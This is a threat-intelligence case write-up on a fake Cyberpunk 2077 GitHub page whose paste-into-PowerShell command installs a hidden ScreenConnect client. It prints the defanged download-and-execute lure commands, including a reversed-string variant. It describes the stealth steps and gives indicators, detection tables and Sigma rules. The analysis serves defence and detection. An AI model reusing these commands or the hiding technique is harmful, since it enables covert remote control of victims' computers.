# Fake Cyberpunk 2077 Installer on GitHub Deploys Hidden ScreenConnect Client for Unattended Remote Access

Category: infrastructure-setup-patterns  
Published: 2026-12-11  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/github-game-lure-hidden-screenconnect

A GitHub page offered Cyberpunk 2077 with one line to paste into PowerShell. The scripts behind that line don't install the game. They are written to install a ScreenConnect client, hide it, and connect it to a server that has nothing to do with the game.

ScreenConnect is a legitimate product that support teams use to reach computers from a distance, and nothing found suggests that its maker, ConnectWise, did anything wrong. Set up like this, it lets whoever runs the server watch and control the computer whenever it is switched on and online.

![hand\-drawn diagram of the attack from the github page to the visitor\'s computer and three servers on one address](images/2241a577a158.png)

*The attack as the README\, scripts and installer describe it\. The numbers follow the text\, not a measured order\. The control server was not contacted*

## The lure

I found the page on 2026-12-11, and the account and the repository behind it were both created on 2026-12-05. The page has a title, a cover picture and system requirements, and near the top a box headed "Quick Install (PowerShell)".

![github repository page with a command marked in red and the words animal crossing new horizons underlined](images/68f0964f8cb6.png)

*The GitHub page on 2026\-12\-11\. \(1\) The command to paste\. \(2\) The box names another game\. The host is live in the picture\, so don\'t open it*

The box says the game will start from the desktop, but the game it names is Animal Crossing New Horizons. The text was probably reused from another page. A second GitHub page with the name of a Pokémon game pointed at the same host and was already gone when I checked it, and on 2026-12-23 two more repositories had a README command with this host.

This is the command:

```
"game";iex (irm cmcfd[.]stream?t=setup)
```

`irm` downloads a text and `iex` runs it as PowerShell, while the word "game" at the start does nothing except print itself. The page asks for an administrator window, so for a visitor who follows it the downloaded script runs with administrator rights.

## The scripts

The first script, 653 bytes long, downloads a second script from the same host, saves it and tries to start it. This first script ran once, in a sandbox that logs any attempt to start another program and doesn't carry it out.

![code editor with the first script and red bars on the lines that download\, save and start the second script](images/fa4c05121924.png)

*The whole first script in a code editor\, address defanged\. The red bars and the notes at the ends of the lines are added*

That second script is more than 3,000 lines long and was read, not run. If it doesn't have administrator rights, it copies itself to a temporary folder and starts again, and it keeps asking after every refusal. Then it downloads an installer from another host, `sc[.]cmcfd[.]us`, and runs it without a window.

Once its own client is installed, the script looks for other ScreenConnect clients and uninstalls them. It knows its own by a fixed code, `85bd2f1a18c85ac2`, and spares only that code and any code on a second list, so a company's own support client could be removed too. What fills that list was not established.

It also sets `SystemComponent` to 1 on its client's uninstall entry. Windows leaves entries with that value out of the list of installed programs, so somebody who looks there won't see it.

![terminal output of three groups of script lines with the silent option\, the removal list and systemcomponent marked](images/5a5c8f7a74d0.png)

*Three recorded outputs joined\, grey lines and marks added\. \(1\) Install without a window\. \(2\) Mark another client for removal\. \(3\) Hide its own entry*

The script leaves antivirus and firewall settings alone, and the client's own service is the only way it starts with Windows.

## The payload

The installer, unpacked on an analysis machine and not run, holds a ScreenConnect client, version 25.2.4.9229. The main programs and two of the libraries carry ConnectWise signatures that were valid when the files were signed, and no sign was found that the program code was changed. The other libraries and the setup helpers carry no such signature. The files were not compared with a copy from ConnectWise, and it was not checked whether the signing certificates were revoked later. The installer around them is unsigned, so the signatures say nothing about who chose its settings.

The client is preset to call `relay[.]cmcfd[.]us` on port 8041 and to accept a connection when nobody is at the computer.

![cyberchef parse uri recipe with the launch parameters as input and the server and port marked in the output](images/dd50db40cf98.png)

*The installer\'s settings\, retyped from the recorded output and split in CyberChef\. Address defanged\, key left out\, red box added*

The icon near the clock, the messages on connecting and the banner that says the computer is being controlled are switched off, although the program's own defaults have them on.

![table of client settings that are all false with the banner\, balloon messages and tray icon rows in red](images/d80503a9eb76.png)

*The 15 recorded lines of the client\'s settings\, retyped as a table\. An empty cell means no recorded line\. Red rows and descriptions are added*

The client runs as a Windows service named `ScreenConnect Client (85bd2f1a18c85ac2)`. It starts with Windows, restarts after its first two failures and also loads in Safe Mode with Networking. The installer includes the standard parts for the Windows sign-in screen, and nothing found shows that they are used here to capture passwords.

## Infrastructure

The attack uses three host names, and on 2026-12-11 all three resolved to `185.161.209[.]195`. The two domains behind them, `cmcfd[.]stream` and `cmcfd[.]us`, were registered through Cloudflare on 2026-12-01 and use the same two name servers. They were probably bought together, but the records don't show by whom.

The name is unusual, and a search for it led to `cmcfd[.]cfd`, registered one day earlier through a different registrar and hosted at a different address, `2.26.150[.]12`. On 2026-12-11 it answered the same `?t=setup` request with a short PowerShell script that fetches a second one, and that second script is written to download a password-protected archive, `/assets/2.zip`, and to start the program inside. From the parts of that program that were read, without running it, I judge it to be a loader that takes orders from a server. The main server named in it, `moooooooooooops[.]cv`, was registered on 2026-11-22 and was not contacted.

The path of that archive makes a better pivot than the name, and this is the search for it on urlscan.io:

```
filename:"assets/2.zip"
```

![urlscan search for the file name assets\/2\.zip with four results on two hosts](images/0e48ea336659.png)

*The search on urlscan\.io on 2026\-12\-24\, limited to the last 30 days without an account\. Don\'t open the addresses in the picture*

On 2026-12-11 the same search, with a longer history, returned scans from 2026-10-18 to 2026-11-30 of six domains and the bare address, all at `2.26.150[.]12`. With `cmcfd[.]cfd`, `csrwin[.]cfd` and `shcmd[.]cfd`, which are tied to the group through their scripts, at least nine domains have used that address. They were registered through one company, Global Domain Group LLC, between 2026-09-11 and 2026-11-30, and on 2026-12-11 the registry had put at least five of them on hold.

![timeline of six domains and one address with registration dates and the days of public scans in 2026](images/6a0587a83da4.png)

*Drawn from the scans found on 2026\-12\-11 and the registration records\. Days without a scan do not show that a host was offline*

The archives of `gitrm[.]sbs`, `gitview[.]sbs`, `viewgit[.]sbs`, `gitsl[.]xyz`, `kernelscv[.]cfd`, `nkrnl[.]cfd` and `shcmd[.]cfd` were not analysed, and requests to the first six on 2026-12-12 got no file. On 2026-12-23 four repositories, one of them a fork, had a README command with `kernelscv[.]cfd` or `nkrnl[.]cfd`. The scripts of `cmcfd[.]cfd` and `shcmd[.]cfd` are described on the page about the [encrypted PowerShell kit](../encrypted-powershell-kit/).

On 2026-12-27 two GitHub pages that offer GTA 6 for the PC had a command with one of these two hosts each. One is a repository and the other is the front page of an organisation. Both write the host name backwards, so a search for the host does not find them. This is the command of the repository:

```
"GTA6PC";iex (irm (-join "dfc[.]dmchs"[-1..-99]))
```

PowerShell turns the text around and joins it to `shcmd[.]cfd`. The word at the start only prints itself, as in the command of the Cyberpunk page.

Nothing I found shows that the same people run both groups. `cmcfd[.]cfd` has nearly the same name as the ScreenConnect domains, was registered one day before them and answered the same `?t=setup` request, but its registrar, hosting and code are different.

![hand\-drawn board of two groups of hosts with their addresses and registration dates](images/24140c7eec0d.png)

*The two groups of hosts side by side\. The dates are the registration dates in 2026*

## Recap

1. The visitor finds a GitHub page that offers a game.
2. The page asks for one line in PowerShell, run as administrator.
3. The first script downloads the second one from `cmcfd[.]stream`.
4. The second script installs ScreenConnect from `sc[.]cmcfd[.]us` without a window.
5. It removes other ScreenConnect clients and hides its own from the list of installed programs.
6. The client starts with Windows and calls `relay[.]cmcfd[.]us` on port 8041.

The domains can be replaced, so also look for the client code in the service name and for a ScreenConnect uninstall entry with `SystemComponent` set to 1.

## Detection

These rows rest on reading the ScreenConnect scripts and the installer and don't cover the second group of hosts. None was observed on a running Windows computer or tested on recorded events of the attack.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `iex (irm cmcfd[.]stream?t=setup)` |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `updatedatav.txt` and `gta6.ps1` in one script block |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `ScreenConnect` and `SystemComponent` in one script block |
| Sysmon | 11 | `TargetFilename` | `gta6.ps1` in the temporary folder of the user |
| Sysmon | 1 | `CommandLine` | `-ExecutionPolicy Bypass` with `gta6.ps1` or with `C:\Windows\Temp\CWInstall_*\Installer.ps1`. The second form appears only when the script starts without administrator rights |
| Sysmon | 1 | `Image`, `CommandLine` | `msiexec.exe` with `/qn` and `C:\Windows\Temp\ConnectWiseControl_` |
| Sysmon | 11 | `TargetFilename` | Files in `C:\Windows\Temp` whose names start with `cw_silent_` or `cw_msi_` |
| Sysmon | 11 | `TargetFilename` | `uninstall-others.log` or `uninstall-others-*.msi.log`, written after its own client is installed |
| Sysmon | 13 | `Image`, `TargetObject`, `Details` | `powershell.exe` setting `SystemComponent` on an uninstall entry to `DWORD (0x00000001)` |
| System | 7045 | `ServiceName` | `ScreenConnect Client (85bd2f1a18c85ac2)` |
| Security, with service auditing on | 4697 | `ServiceName` | `ScreenConnect Client (85bd2f1a18c85ac2)` |
| Windows file system | none | SHA-256 | `fe316d6dc918504afa5062c08a32dfd91a0518b3ef4b5d90d3f028810858addd`, the installer. The server may build a new one for each download |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Sysmon | 22 | `QueryName` | `cmcfd[.]stream`, `sc[.]cmcfd[.]us` or `relay[.]cmcfd[.]us` |
| Sysmon | 3 | `DestinationIp`, `DestinationPort` | `185.161.209[.]195` and `8041` |
| Web proxy that reads encrypted traffic | none | URL | `cmcfd[.]stream/updatedatav.txt` |
| Web proxy that reads encrypted traffic | none | URL | `sc[.]cmcfd[.]us/Bin/ScreenConnect[.]ClientSetup[.]msi` |

### Repository artifacts

| Where | What to match |
|---|---|
| README | `iex (irm` with `?t=setup` |
| README | A box headed `Quick Install (PowerShell)` that names another game than the title |

### Sigma rules

PowerShell Hides a Program From the List of Installed Programs, experimental, a hunt for the `SystemComponent` row of Sysmon.

```yaml
title: PowerShell Hides a Program From the List of Installed Programs
id: f2dfa2cb-0213-4b18-be0a-9418449f0f14
status: experimental
description: |
    A hunt, no alert. PowerShell sets SystemComponent to 1 on an uninstall entry, so the program is left out of the list of installed programs.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.defense-impairment
    - attack.stealth
    - attack.t1112
    - attack.t1564
    - lolhub.readme-paste-trap
    - groundwork.github-game-lure-hidden-screenconnect
logsource:
    product: windows
    category: registry_set
    definition: Sysmon event 13, registry logging must cover the uninstall keys
detection:
    selection:
        TargetObject|contains: '\CurrentVersion\Uninstall\'
        TargetObject|endswith: '\SystemComponent'
        Details: 'DWORD (0x00000001)'
        Image|endswith: '\powershell.exe'
    condition: selection
falsepositives:
    - Installation and packaging scripts that hide a helper entry on purpose
level: low
```

Script Names a Remote Support Client and the Value That Hides a Program, experimental, a hunt for the third endpoint row.

```yaml
title: Script Names a Remote Support Client and the Value That Hides a Program
id: fdc606da-a00e-4cdb-a7f4-bbed667a1c2a
status: experimental
description: |
    A hunt, no alert. One script block names ScreenConnect and the registry value SystemComponent.
    Windows leaves a program with that value out of the list of installed programs. Read what the script does with it.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.stealth
    - attack.command-and-control
    - attack.t1219
    - attack.t1564
    - lolhub.readme-paste-trap
    - groundwork.github-game-lure-hidden-screenconnect
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection:
        ScriptBlockText|contains|all:
            - 'ScreenConnect'
            - 'SystemComponent'
    condition: selection
falsepositives:
    - Inventory and removal scripts of support teams that read the value and name the product
level: low
```

## Defense

**If you ran the command**

- Take the computer off the network, and assume that someone could see the screen, use the keyboard and copy files from the moment the command ran.
- From a different device that you trust, change the passwords you used or saved on that computer, starting with e-mail and banking, and sign out every other session. You should also change the Windows password of that computer.
- Reinstalling Windows is safer than removing ScreenConnect alone, because whoever had access could have installed more.

**For defenders**

- Search for the service `ScreenConnect Client (85bd2f1a18c85ac2)` and for connections to `cmcfd[.]stream`, `sc[.]cmcfd[.]us`, `relay[.]cmcfd[.]us` and `185.161.209[.]195`, and do not rely on the list of installed programs, where the client is hidden. Finding nothing does not prove that a computer is clean.
- A connection to one of the other hosts in the indicator list points to the second group described under Infrastructure and not to ScreenConnect.
- Keep the `cw_silent_` and `cw_msi_` log files in `C:\Windows\Temp` before a computer is rebuilt, since they show that the script ran and which steps it reached.
- Where ScreenConnect is used for your own support, compare the client code in the service name with your own, and check that your own client is still installed after an incident like this.
- Treat a page that asks people to paste a command into PowerShell to get a game as a warning sign, and tell users the same.

## Unknowns

The second script and the installer were not run and the remote-control service was not contacted, so the steps after the first script come from reading the code. For the second group the scripts and part of one program were read, and it is not known what either group did on any computer that ran the command. I don't know who runs these hosts or how many people ran the command. When its counters were read on 2026-12-17, the repository had no stars, forks or watchers, and GitHub shows page views only to people with write access.

## Notes

- Each host is listed by its role, and in the ScreenConnect attack the README command names the delivery host, the second script names the installer download host and the installer's settings name the remote-access server.
- The other hosts belong to the second group described under Infrastructure. Where their rows say first-stage script or next stage, they mean the scripts and archives described there.
- The address `2.26.150[.]12` has a row of its own because a public scan of it holds the same page as hosts in that group. The match alone does not show that it delivered anything.
- Four of the listed files come from the ScreenConnect attack. They are the first script, the second script both as downloaded and as written to disk in the sandbox, and the installer. On a real Windows computer the hash of the script on disk may differ.
- The file whose hash begins with `80404bc8` is the first script of `shcmd[.]cfd`, a host of the second group.
- The installer had the same hash in both downloads, but the server may build a new one for each download, so a different hash does not rule it out.

## Indicators

You can find all 23 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `moooooooooooops[.]cv` | domain | command-and-control host |
| `relay[.]cmcfd[.]us` | domain | remote-access server |
| `cmcfd[.]stream` | domain | delivery host |
| `sc[.]cmcfd[.]us` | domain | installer download host |
| `cmcfd[.]cfd` | domain | next-stage host |
| `shcmd[.]cfd` | domain | next-stage host |
| `csrwin[.]cfd` | domain | next-stage host |
| `gitrm[.]sbs` | domain | next-stage archive host |
| `gitview[.]sbs` | domain | next-stage archive host |
| `viewgit[.]sbs` | domain | next-stage archive host |
| `gitsl[.]xyz` | domain | next-stage archive host |
| `kernelscv[.]cfd` | domain | next-stage archive host |
| `nkrnl[.]cfd` | domain | next-stage archive host |
| `2.26.150[.]12` | IP address | host with the same page |
| `Cyberpunk-2077s/.github` | GitHub repository | lure repository |
| `Grand-Theft-Auto-V-pc/.github` | GitHub repository | lure repository |
| `Grand-Theft-Auto-VI-6/.github` | GitHub repository | lure repository |
| `KhanComplete/kickb-software` | GitHub repository | lure repository |
| `TalonLaborerRace/meteorclient` | GitHub repository | lure repository |
| `Stratumuodolmen/valorant-hacks` | GitHub repository | lure repository |
| `jerrykerol416/GTA6-Ported` | GitHub repository | lure repository |
| `RogueJouninTower/gta-6-density` | GitHub repository | lure repository |
| `GTA-6-Pc-Port-Download/.github` | GitHub repository | lure repository |

## Files

| SHA-256 | What it is |
| --- | --- |
| `80272404eb60b1e7f3f91b1590f86f73016d5295dead097181754eae6b46821c` | loader script |
| `b0bfdd4e4152c5a8ff46263e4fe3ef81bf4b1365471693fb53050e2d80e231c7` | loader script |
| `a2a8d42b3f18418c394af1e777bc346d324841b0b6daa5580085877a49ce5ab2` | loader script |
| `fe316d6dc918504afa5062c08a32dfd91a0518b3ef4b5d90d3f028810858addd` | installer |
| `80404bc84994f772361ae12cc6344491080e43e3a89d5185d19174b808df81c1` | loader script |
